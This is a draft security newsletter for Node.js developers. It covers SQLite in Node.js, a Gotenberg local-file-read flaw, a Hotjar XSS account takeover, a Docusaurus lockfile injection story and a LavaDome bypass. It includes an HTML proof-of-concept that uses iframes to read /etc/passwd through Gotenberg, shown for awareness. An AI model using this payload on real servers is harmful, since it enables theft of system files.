---
title: "SQLite in Node.js, Supply Chain Security stories with LavaDome, Docusaurus lockfile-lint, Gotenberg XSS, and Hotjar Account Takeover"
author: "Liran Tal"
description: 
pubDate: 2025-12-12
slug: "a"
draft: true
image: ~/../public/images/newsletter/sqlite-in-nodejs-22.5.0.png
---

## Headlines

[SQLite landed in Node.js 22.5.0](https://nodejs.org/api/sqlite.html) - SQLite in Node.js goes mainstream, just require the new `node:sqlite` module (no longer behind the previous command-line flag `--experimental-sqlite`). Shout out to [Colin Ihrig](https://github.com/cjihrig) for landing this pull request so you can now do this in native Node.js:

```js
'use strict';
const { DatabaseSync } = require('node:sqlite');
const database = new DatabaseSync(':memory:');

database.exec(`
  CREATE TABLE data(
    key INTEGER PRIMARY KEY,
    value TEXT
  ) STRICT
`);

const insert = database.prepare('INSERT INTO data (key, value) VALUES (?, ?)');
```

[Gotenberg local file read](https://security.snyk.io/vuln/SNYK-GOLANG-GITHUBCOMGOTENBERGGOTENBERGV8PKGGOTENBERG-7537081) - Gotenberg is a Docker-powered stateless API for PDF files, and was found vulnerable to local file read, making this proof-of-concept easily deployed to steal files from any server running it:

```html
<div class="page-break-after">
    <h2>/etc/passwd</h2>
    <iframe src="/etc/passwd"></iframe>

    <h2>\\localhost/etc/passwd</h2>
    <iframe src="\\localhost/etc/passwd"></iframe>
</div>
```

This exploit was [made public](https://github.com/DownUnderCTF/Challenges_2024_Public/blob/main/web/hah-got-em/solve/WRITEUP.md) as part of the DownUnder CTF (Capture The Flag) campaign 👏

---

[From Cross-site Scripting to Account TakeOver with the help of Hotjar](https://salt.security/blog/over-1-million-websites-are-at-risk-of-sensitive-information-leakage---xss-is-dead-long-live-xss) - A good write-up by the Salt Security team on how they found millions of websites using Hotjar vulnerable to XSS that can be elevated along with an OAuth flow to compromise accounts.

![hotjar cross-site scripting to account takeover from salt security](/images/newsletter/hotjar-xss-account-takeover.png)

---
​
What's happening in this lockfile diff?

![facebook docusaurus project lockfile injection story](/images/newsletter/facebook-docusaurus-lockfile-injection.png)

Sebastien Lorber, maintainer of Docusaurus, caught that [pull request](https://github.com/facebook/docusaurus/pull/10266) making changes to dependencies and updating the lockfile too with a weird change. This case was an innocent mistaken that exposed a developer's internal company npm proxy, but Sebastien well understood the potential impact for lockfile injection and added [lockfile-lint](https://github.com/lirantal/lockfile-lint) as part of the project's CI security. The full story about [the mysterious supply chain concern of string-width-cjs npm package](https://snyk.io/blog/supply-chain-string-width-cjs-npm/).

[LavaDome bypass by detecting character height](https://github.com/LavaMoat/LavaDome/issues/48) - An interesting case that makes use of fonts and CSS rules to escape a sandbox and mutate the DOM. The specificity that requires the proof-of-concept to work shows how much the browser is complicated and hard to predict.

---

## 📦 On npm

Stephan Meijer published [git-insight](https://www.npmjs.com/package/git-insight) to help you collect git and repository statistics across your entire user/organization on GitHub:

![npm package git insight](/images/newsletter/npm-package-git-insight.png)

## ❗ New Security Vulnerabilities

- **langchain** found vulnerable to CVE-2024-7042 [SQL Injection](https://security.snyk.io/vuln/SNYK-JS-LANGCHAIN-8310492), 29 Oct 2024

## 💼 Hiring

- **Entro Security** is hiring for [Backend Engineer – NodeJS](https://entro.security/career/backend-engineer-nodejs/) in Tel Aviv 🇮🇱
- **Jit** is hiring for [FullStack Engineer](https://www.jit.io/jobs/sr-full-stack-engineer) in Tel Aviv 🇮🇱
